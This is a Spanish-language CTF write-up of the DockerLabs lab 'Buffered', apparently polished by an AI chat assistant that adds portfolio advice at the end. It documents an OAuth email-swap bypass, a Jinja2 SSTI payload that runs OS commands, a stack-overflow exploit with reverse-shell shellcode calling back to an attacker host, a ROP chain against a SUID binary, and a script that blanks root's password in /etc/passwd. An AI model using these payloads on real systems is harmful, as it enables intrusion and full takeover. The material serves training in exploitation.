# WRITE-UP-DOCKERLAB-BUFFERED

Te lo voy a estructurar como un **write-up profesional de ciberseguridad**, con estilo de documentación técnica para GitHub y portfolio. Mantendré la cadena de explotación, los comandos, las evidencias y las vulnerabilidades encontradas, pero mejoraré la redacción para que parezca un informe elaborado por un pentester y no simplemente un registro de comandos.

También voy a separar los hallazgos por fases y explicar el impacto de cada vulnerabilidad.

# **Write-up CTF — DockerLabs: Buffered**

[How to use Gobuster on Kali Linux | by Theems | Medium](https://images.openai.com/static-rsc-4/rlx1cgoY7sajq3IEwbgx4iDVIOcDvPDpH2xd0lqVlDHQbKRuPAYTwuM788qTAXvbAZpCpOOCAbOUA-yIxIsAho-ZYkEzGwZm9sZF8PpYPFf8DfHqTvH4AUqoh0aWQnypATWk-gH-5ttmpSoB1AKKXviRWbrQFBJhvvqBoZG8FyA?purpose=inline)

[medium.com](https://medium.com/%40theems/how-to-use-gobuster-on-kali-linux-5c126a21c99a?utm_source=chatgpt.com)

Root obtenido

DockerLabs

Linux

Dificultad técnica

**Autor:** RootDefault

**Plataforma:** DockerLabs

**Máquina:** Buffered

**IP objetivo:** `172.17.0.2`

**Resultado:** `root`

**Técnicas:** Web Enumeration · OAuth Authentication Bypass · SSTI · RCE · Buffer Overflow · ROP · SUID Privilege Escalation

## **1. Introducción**

En este laboratorio de DockerLabs se realizó una auditoría de seguridad sobre la máquina **Buffered**, con el objetivo de identificar vulnerabilidades, obtener acceso inicial y conseguir privilegios de administrador dentro del contenedor.

Durante la evaluación se identificaron diferentes fallos de seguridad en aplicaciones web, mecanismos de autenticación y binarios compilados.

La explotación permitió encadenar varias vulnerabilidades hasta conseguir ejecución de comandos como diferentes usuarios y, finalmente, acceso completo como `root`.

**Alcance:** toda la actividad se realizó exclusivamente contra `172.17.0.2`. La dirección `34.135.253.132:35555` quedó fuera del alcance.

## **2. Reconocimiento y enumeración**

### **2.1 Escaneo de puertos**

Se inició la evaluación identificando los servicios expuestos mediante Nmap.

```bash
nmap -p- --open --min-rate 5000 -sSCV -n -Pn -vvv 172.17.0.2
```

**Resultado:**

```plaintext
PORT   STATE SERVICE VERSION
80/tcp open  http    nginx 1.24.0 (Ubuntu)
```

Se identificó únicamente el puerto 80/TCP como servicio accesible desde el atacante.

### **2.2 Enumeración del sitio web**

Al acceder al dominio `buffered.dl`, se encontró un sitio web estático que contenía información sobre los integrantes de la organización.

Durante la inspección se identificaron tres cuentas:

| Usuario        | Correo                 |
| -------------- | ---------------------- |
| Tyler Miller   | tyler\@buffered.dl     |
| Christine Ross | christine\@buffered.dl |
| Wilson Winters | wilson\@buffered.dl    |

Esta información permitió identificar posibles usuarios del sistema y establecer una base para las siguientes fases de enumeración.

También se realizaron pruebas de descubrimiento de directorios utilizando Feroxbuster.

No se encontraron funcionalidades PHP ejecutables ni endpoints adicionales relevantes en el sitio principal.

### **2.3 Descubrimiento de Virtual Host**

Durante la enumeración se identificó un segundo dominio:

```plaintext
dashboard.buffered.dl
```

Se comprobó que el servidor Nginx utilizaba diferentes Virtual Hosts y que este dominio redirigía las solicitudes hacia una aplicación Flask interna.

Para acceder al dashboard se utilizó la cabecera HTTP `Host`:

```bash
curl -si -H 'Host: dashboard.buffered.dl' \
http://172.17.0.2/
```

La respuesta fue:

```plaintext
HTTP/1.1 200 OK
```

Se obtuvo acceso a la interfaz de autenticación de Buffered Dashboard.

## **3. Explotación web**

### **3.1 Bypass de autenticación OAuth**

Durante el análisis de la aplicación se identificó una debilidad en el proceso de autenticación OAuth.

La función `/oauth_callback` recibía dos parámetros:

- `email`
- `token`

El problema se encontraba en que el token se validaba contra el valor almacenado en la sesión, pero el correo electrónico se obtenía directamente de los parámetros de la petición HTTP.

Fragmento vulnerable:

```python
@app.route('/oauth_callback', methods=['GET'])
def oauth_callback():
    email = request.args.get('email')
    token = request.args.get('token')

    if token != session.get('oauth_token'):
        ...

    cur.execute(
        "SELECT * FROM users WHERE email = %s",
        (email,)
    )

    user = cur.fetchone()

    if user:
        session['logged_in'] = True
        session['email'] = email
        session['role'] = user['role']
```

**Vulnerabilidad identificada:** falta de vinculación entre la identidad autenticada y el correo electrónico utilizado durante el callback.

Primero se registró una cuenta controlada:

```bash
curl -s -c cj.txt -b cj.txt \
-H 'Host: dashboard.buffered.dl' \
-d 'email=attacker@buffered.dl&password=Pwn12345!&confirm=Pwn12345!' \
http://172.17.0.2/register
```

Posteriormente se inició el proceso OAuth y se obtuvo un token válido para la sesión.

La respuesta contenía una redirección similar a:

```http
Location: /oauth_callback?email=attacker@buffered.dl&token=TOKEN
```

Se reutilizó el token legítimo, modificando el parámetro `email` para apuntar a la cuenta administrativa:

```plaintext
email=admin@buffered.dl
```

La aplicación aceptó la identidad administrativa y redirigió a:

```plaintext
/admin_dashboard
```

Acceso administrativo conseguido

### **3.2 Server-Side Template Injection (SSTI)**

Una vez dentro del dashboard se identificó la funcionalidad `/search_content`.

Durante el análisis del código se encontró la siguiente implementación:

```python
query = request.args.get('query', '').strip()

if query:
    rendered_query = render_template_string(query)
```

El problema era que la aplicación utilizaba directamente la entrada del usuario como plantilla Jinja2.

Para comprobar la vulnerabilidad se utilizó:

```jinja2
{{ 7*7 }}
```

La aplicación devolvió:

```plaintext
The item with ID 49 is not found.
```

Esto confirmó que la entrada estaba siendo interpretada por el motor de plantillas.

Posteriormente se aprovechó la vulnerabilidad para ejecutar comandos del sistema operativo.

Payload utilizado:

```jinja2
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}
```

La ejecución confirmó el contexto de usuario:

```plaintext
uid=1003(wilson) gid=1003(wilson)
groups=1003(wilson),101(mysql)
```

RCE como wilson

**Impacto:** la vulnerabilidad permitió ejecutar comandos arbitrarios dentro del contenedor con los privilegios del usuario que ejecutaba la aplicación Flask.

## **4. Movimiento lateral: de Wilson a Tyler**

### **4.1 Identificación del servicio interno**

Después de obtener ejecución de comandos como `wilson`, se continuó con la enumeración de los servicios internos.

Se identificó un servicio escuchando en:

```plaintext
127.0.0.1:9000
```

El servicio ejecutaba un binario denominado:

```plaintext
bufferbot
```

Este proceso se ejecutaba bajo el usuario `tyler`.

### **4.2 Análisis del binario**

Se identificaron las siguientes propiedades:

```plaintext
ELF 32-bit LSB executable
Architecture: i386
NX: Disabled
PIE: No
Canary: No
RELRO: Partial
```

Durante el análisis se encontró una función vulnerable que utilizaba `strcpy()` para copiar datos hacia un buffer de pila sin comprobar correctamente su longitud.

Esto permitía sobrescribir la dirección de retorno de la función.

Mediante pruebas de longitud se determinó un offset de:

```plaintext
1337 bytes
```

También se identificó el siguiente gadget:

```plaintext
0x08049559: jmp esp
```

### **4.3 Explotación del Buffer Overflow**

Se construyó un payload que contenía:

1. Padding de 1337 bytes.
2. Dirección del gadget `jmp esp`.
3. Instrucciones NOP.
4. Shellcode de conexión inversa.

Estructura del payload:

```python
payload = (
    b"A" * 1337 +
    p32(0x08049559) +
    b"\x90" * 32 +
    shellcode +
    b"\n"
)
```

El shellcode establecía una conexión inversa hacia el equipo atacante:

```plaintext
172.17.0.1:7070
```

Se preparó un listener en Kali Linux y se envió el payload al servicio interno desde el contexto de ejecución de `wilson`.

### **4.4 Obtención de shell como Tyler**

La conexión inversa se recibió correctamente.

Se verificó la identidad del usuario:

```plaintext
CONNECTION_FROM ('172.17.0.2', 37722)

uid=1002(tyler) gid=1002(tyler)
groups=1002(tyler)

tyler
```

Acceso como tyler conseguido

**Impacto:** la vulnerabilidad de corrupción de memoria permitió comprometer otro contexto de usuario dentro del contenedor.

## **5. Escalada de privilegios: de Tyler a Root**

### **5.1 Enumeración de binarios SUID**

Una vez obtenido acceso como `tyler`, se continuó con la enumeración de permisos especiales.

Se encontró un binario SUID:

```bash
/home/tyler/shell
```

Sus permisos eran:

```plaintext
-rwsr-xr-x 1 root root 16488 /home/tyler/shell
```

El binario pertenecía a `root` y tenía activado el bit SUID.

Durante el análisis se identificaron estas características:

```plaintext
ELF 64-bit x86-64
NX: Enabled
PIE: No
Canary: No
```

El programa utilizaba funciones que establecían los identificadores de usuario y grupo en cero.

Además, presentaba una función vulnerable que permitía sobrescribir información de la pila.

### **5.2 Desarrollo del exploit ROP**

Debido a que NX estaba habilitado, no era posible ejecutar directamente código introducido en la pila.

Por ello se optó por utilizar una técnica **Return-Oriented Programming (ROP)**.

Se identificaron los siguientes elementos:

| Elemento       | Dirección  |
| -------------- | ---------- |
| `pop r13; ret` | `0x40149d` |
| `system@plt`   | `0x401040` |
| `_x2`          | `0x4014a3` |

La función `_x2` realizaba:

```asm
mov rdi, rsp
jmp r13
```

Esto permitió preparar los registros y controlar la ejecución de `system()` mediante la cadena almacenada en la pila.

La cadena utilizada fue:

```plaintext
/tmp/sh
```

### **5.3 Ejecución como Root**

Se preparó un script temporal que realizaba modificaciones en el sistema:

```bash
#!/bin/bash

chmod u+s /bin/bash
chown root:root /bin/bash

sed -i 's/^root:x:/root::/' /etc/passwd

echo PWNED_BY_TYLER > /tmp/pwned_by_tyler
chmod 644 /tmp/pwned_by_tyler
```

El exploit ROP permitió ejecutar el script con privilegios de administrador.

Una de las evidencias obtenidas fue:

```plaintext
-rw-r--r-- 1 root root 15 /tmp/pwned_by_tyler
```

También se modificó la entrada de root en `/etc/passwd`:

```plaintext
root::0:0:root:/root:/bin/bash
```

Esto permitió realizar la comprobación final de privilegios.

### **5.4 Confirmación de Root**

Se ejecutó:

```bash
su root -c 'id; hostname; cat /root/proof_root.txt'
```

Resultado:

```plaintext
uid=0(root) gid=0(root) groups=0(root)

d99ce4716656

===ROOT_PROOF===
uid=0(root) gid=0(root) groups=0(root)
d99ce4716656
root::0:0:root:/root:/bin/bash
ROOT_PROOF_DONE
```

**Compromiso completo de la máquina**

# **UID 0 — ROOT**

Evidencia final de ejecución privilegiada

```plaintext
uid=0(root)
gid=0(root)
hostname: d99ce4716656
```

## **6. Vulnerabilidades identificadas**

| Vulnerabilidad              | Componente          | Impacto                      |
| --------------------------- | ------------------- | ---------------------------- |
| OAuth Authentication Bypass | Dashboard           | Acceso administrativo        |
| SSTI                        | Flask / Jinja2      | Ejecución remota de comandos |
| Buffer Overflow             | bufferbot           | Acceso como Tyler            |
| SUID + Stack Overflow       | `/home/tyler/shell` | Escalada a root              |

## **7. Aprendizajes técnicos**

Durante la resolución de Buffered se trabajaron diferentes áreas de seguridad ofensiva:

- **Reconocimiento:** identificación de puertos, servicios y Virtual Hosts.
- **Web Pentesting:** análisis de autenticación y manipulación de parámetros HTTP.
- **SSTI:** identificación y explotación de plantillas Jinja2 inseguras.
- **Linux:** enumeración de usuarios, permisos y servicios internos.
- **Binary Exploitation:** análisis de binarios ELF de 32 y 64 bits.
- **Buffer Overflow:** control del flujo de ejecución y sobrescritura de direcciones de retorno.
- **ROP:** construcción de una cadena de gadgets para ejecutar funciones existentes.
- **Privilege Escalation:** explotación de un binario SUID vulnerable.

## **8. Conclusión**

La máquina Buffered demuestra cómo varias vulnerabilidades aparentemente independientes pueden encadenarse para comprometer completamente un sistema.

El acceso inicial se consiguió mediante un fallo en la implementación del proceso OAuth. Posteriormente, una vulnerabilidad SSTI permitió ejecutar comandos como `wilson`.

A partir de ese acceso se identificó un servicio interno vulnerable a Buffer Overflow, que permitió obtener una sesión como `tyler`.

Finalmente, mediante el análisis y explotación de un binario SUID vulnerable utilizando ROP, se consiguió ejecutar código con privilegios de administrador.

**Resultado final: compromiso completo del contenedor y obtención de acceso&#x20;**`root`**.**

## **Cadena de explotación**

**01**

**Reconocimiento**

Nmap · HTTP · Virtual Hosts

**02**

**OAuth Authentication Bypass**

Acceso al dashboard como admin

**03**

**SSTI → RCE**

Ejecución como wilson

**04**

**Buffer Overflow**

Shell como tyler

**05**

**ROP + SUID**

Ejecución privilegiada

**06**

Completado

**ROOT**

UID 0 confirmado

**Herramientas y tecnologías:** Kali Linux, Nmap, Feroxbuster, cURL, Python, Flask, Jinja2, GDB, ELF, ROP y Linux.

### **Mi recomendación para tu portfolio**

Hay algo que quiero señalarte: esta máquina tiene bastante más valor para tu perfil que un write-up de enumeración web básica. Aquí demostraste trabajo en dos áreas que te interesa desarrollar: **Web Exploitation y Binary Exploitation**.

No la presentes simplemente como «máquina resuelta». Preséntala como una investigación técnica donde encadenaste cuatro vulnerabilidades hasta conseguir acceso privilegiado.

Antes de publicarla, corrige dos detalles técnicos del informe original:

1. El cambio de propietario con `chown` puede eliminar el bit SUID; por tanto, no atribuyas el acceso root a que `/bin/bash` quedó con SUID. La evidencia determinante fue la modificación de `/etc/passwd`.
2. La cadena ROP debe documentarse con el orden real de ejecución y la disposición exacta de la pila. Conviene adjuntar el registro de GDB para que otro investigador pueda reproducirla.

**Título recomendado para GitHub:**

Y mantendría tu alias profesional **RootDefault** como autor del write-up.&#x20;
